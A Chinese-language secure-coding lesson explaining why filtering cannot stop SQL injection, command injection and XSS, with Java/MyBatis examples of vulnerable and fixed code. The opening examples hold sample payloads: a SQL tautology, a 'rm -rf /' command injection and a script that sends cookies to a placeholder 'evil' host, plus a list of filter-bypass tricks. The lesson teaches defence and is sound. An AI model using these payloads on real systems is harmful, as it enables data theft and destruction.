---
id: "053"
slug: injection-xss
title: 注入与 XSS：为什么「过滤」永远不够
angle: 数据一旦被当成代码执行，就注定了——唯一的解法是「分开」
layer: security
stage: half
order: 53
principles: [security, pitfalls]
---

# 053 · 注入与 XSS：为什么「过滤」永远不够

> **引用原理**：`19-安全边界`、`10-陷阱与失效模式`
> **本篇是半留白**：错误写法与机制已给，正确写法请先自己写。
> **核心反直觉结论**：注入的根因不是「字符太危险」，而是**「数据」被当成了「代码」的一部分**。所以「过滤危险字符」是错的方向（永远有绕过方式），唯一的解法是**让数据和代码从结构上分开**——SQL 用参数化，HTML 用上下文转义，命令用数组参数。

---

## 现象（同一类错误的三张脸）

```java
// ① SQL 注入（MyBatis 用了 ${}）
@Select("SELECT * FROM orders WHERE status = '${status}'")
List<Order> findByStatus(String status);
// 传 status = "' OR '1'='1" → 全表返回

// ② 命令注入
Runtime.getRuntime().exec("ping -c 1 " + ip);
// 传 ip = "127.0.0.1; rm -rf /" → 执行任意命令

// ③ 反射型 XSS（把参数直接写回页面）
resp.getWriter().write("<div>你好 " + request.getParameter("name") + "</div>");
// 传 name = "<script>fetch('//evil/?c='+document.cookie)</script>"
```

---

## 一、为什么错（机制层）

**核心机制：解析器把「字符串里的内容」当成了「语法」。**

| 场景 | 「代码」与「数据」的边界 | 出错方式 |
|---|---|---|
| SQL | 语句结构 vs 值 | 值里的 `'` 闭合了字符串，后面的内容变成了 SQL |
| HTML | 标签/属性 vs 文本 | 文本里的 `<script>` 被浏览器当标签执行 |
| Shell | 命令 + 参数 vs 参数值 | `;` `&&` `|` 把一段命令变成多条 |
| 模板 | 模板语法 vs 变量内容 | 变量里含 `{{ }}` 被当模板求值 |

**为什么「过滤」不行**：过滤是「猜攻击者会用什么编码」——而绕过方式无穷多：
- SQL：大小写、注释 `/**/`、URL 编码、宽字节、`0x` 十六进制、函数替换
- XSS：`<img onerror>`、`<svg/onload>`、大小写、`&#x3c;`、`javascript:`、属性内注入

**唯一可靠的做法**：**让解析器永远把「值」当值**（参数化 / 转义），而不是试图「洗掉危险的字符」。

---

## 二、什么时候必现 / 什么时候隐藏

| 写法 | 结果 |
|---|---|
| MyBatis `${}` 拼接 | 必现（只要参数可控） |
| `ORDER BY ${col}` / 动态表名 | 必现（**无法参数化**，必须白名单） |
| JdbcTemplate 字符串拼接 | 必现 |
| 前端框架默认转义（Vue/React `{{ }}`） | **多数安全**；但 `v-html`/`dangerouslySetInnerHTML` 是坑 |
| 富文本（允许 HTML） | **必须白名单过滤**（不是转义） |
| 参数化 `${}` 用在 `IN (...)` | 常见误用：`IN` 列表要 `foreach` + `#{}` |

**为什么测试没发现**：测试只传正常参数（`status=PAID`），从没传「恶意字符串」。**安全测试要专门喂「攻击载荷」**（`' or 1=1`、`<script>`、`; rm -rf`）。

---

## 三、正确写法（先自己写，再看参考）

<details>
<summary>点开：三类注入的正确解法</summary>

**① SQL：参数化（唯一解）**

```java
// MyBatis：#{} 会变成 PreparedStatement 的占位符
@Select("SELECT * FROM orders WHERE status = #{status}")
List<Order> findByStatus(String status);
```

**`${}` vs `#{}`**：`#{}` = 占位符（安全，先编译后绑值）；`${}` = 字符串替换（**注入点**）。只有「表名/列名/排序」这类**结构**无法参数化，此时必须**白名单**：

```java
// 排序字段：白名单映射，不接受任意字符串
String col = ALLOWED_SORT.getOrDefault(sort, "create_time");
String sql = "ORDER BY " + col + " DESC";
```

**② 命令：数组参数 + 不做 shell 解释**

```java
// ❌ 拼接 → 注入
Runtime.exec("ping -c 1 " + ip);
// ✅ 数组形式（不经过 shell 解析），并且 ip 做格式校验
new ProcessBuilder("ping", "-c", "1", ip).start();
```

能用库就别用命令（如用 Java 库做 ping/文件操作）。必须用时：**白名单 + 数组参数 + 不调用 shell（`sh -c`）**。

**③ XSS：按上下文转义**

- HTML 文本 → HTML 实体转义（`<` → `&lt;`）
- 属性值 → 属性转义（且属性要**加引号**）
- JS 里 → JS 转义（不要直接把值嵌进 `<script>` 里，用 `data-*` 传）
- URL 参数 → URL 编码

**现代框架（Vue/React）默认会做 HTML 转义** → 只要不用 `v-html` / `dangerouslySetInnerHTML` 就基本安全。**富文本**（需要渲染 HTML）→ 用**白名单库**（如 OWASP Java HTML Sanitizer / DOMPurify），而不是「过滤 script 标签」。

**④ CSP 作为兜底**
`Content-Security-Policy` 限制脚本来源（禁 inline script）→ 即使漏了 XSS，攻击者也难以执行外部脚本。**它是兜底，不是替代转义**。

</details>

## 四、为什么另一种「修正」不行

<details>
<summary>点开：常见误修</summary>

| 误修 | 为什么不行 |
|---|---|
| 「过滤掉单引号 / `<script>`」 | 绕过方式无穷（编码、大小写、事件属性、标签变体） |
| 「在前端做校验」 | 前端可绕过（直接调接口/改 JS） |
| 「用 `StringEscapeUtils.escapeSql`」 | 已废弃/不可靠；且**参数化才是正解** |
| 「把 `'` 换成 `''`」 | 只覆盖了单引号场景，注释/编码绕过 |
| 「富文本也转义掉所有 HTML」 | 功能没了（富文本要能显示标签）→ 应该**白名单**而不是转义 |
| 「上了 WAF 就没事了」 | WAF 是概率拦截，绕过方法很多；**代码里要安全** |
| 「只在入口做一次统一过滤」 | 不同上下文（HTML/SQL/JS）转义规则不同，统一过滤做不到正确 |

</details>

---

## 五、这道题的延伸考点

1. **日志注入**：用户输入直接进日志 → 换行符伪造日志、超大内容打爆磁盘 → 要转义/截断。
2. **`ORDER BY ${}` / 动态表名**：最容易被忽略的**无法参数化**场景 → 必须白名单。
3. **`IN (...)` 列表**：常见误用 `${}` 拼接 → 要 MyBatis `foreach` + `#{}`。
4. **二、三阶注入**：用户输入存库 → 后台管理读取并**拼进 SQL** → 在后台触发注入（前端看不到）。
5. **反序列化**：Jackson/Fastjson 反序列化漏洞、`readObject` 危险 → 别反序列化不可信数据（`@JsonTypeInfo`、`enableDefaultTyping` 是坑）。

---

## 这道题的评分点

| 层级 | 表现 |
|---|---|
| 中级 | 知道「要过滤特殊字符」 |
| 准高级 | 知道「参数化」，能说出 `#{}` vs `${}` |
| 高级 | 知道上下文转义、富文本白名单、无法参数化时白名单、CSP 兜底 |

---

## 迁移提示

同一「数据 vs 代码」本质的其他注入：

- 命令注入（`ProcessBuilder`/shell）
- 模板注入（SSTI、`SpEL`、`OGNL`）→ 不要拼接用户输入到表达式
- LDAP/NoSQL 注入（`$where`、`$gt`）
- 反序列化（不可信数据的对象反序列化）
- 日志注入 / CRLF 注入（HTTP header 注入）

**遇到任何「把用户输入拼进语句/模板」的地方，先问：能不能参数化？如果不能，白名单是什么？**
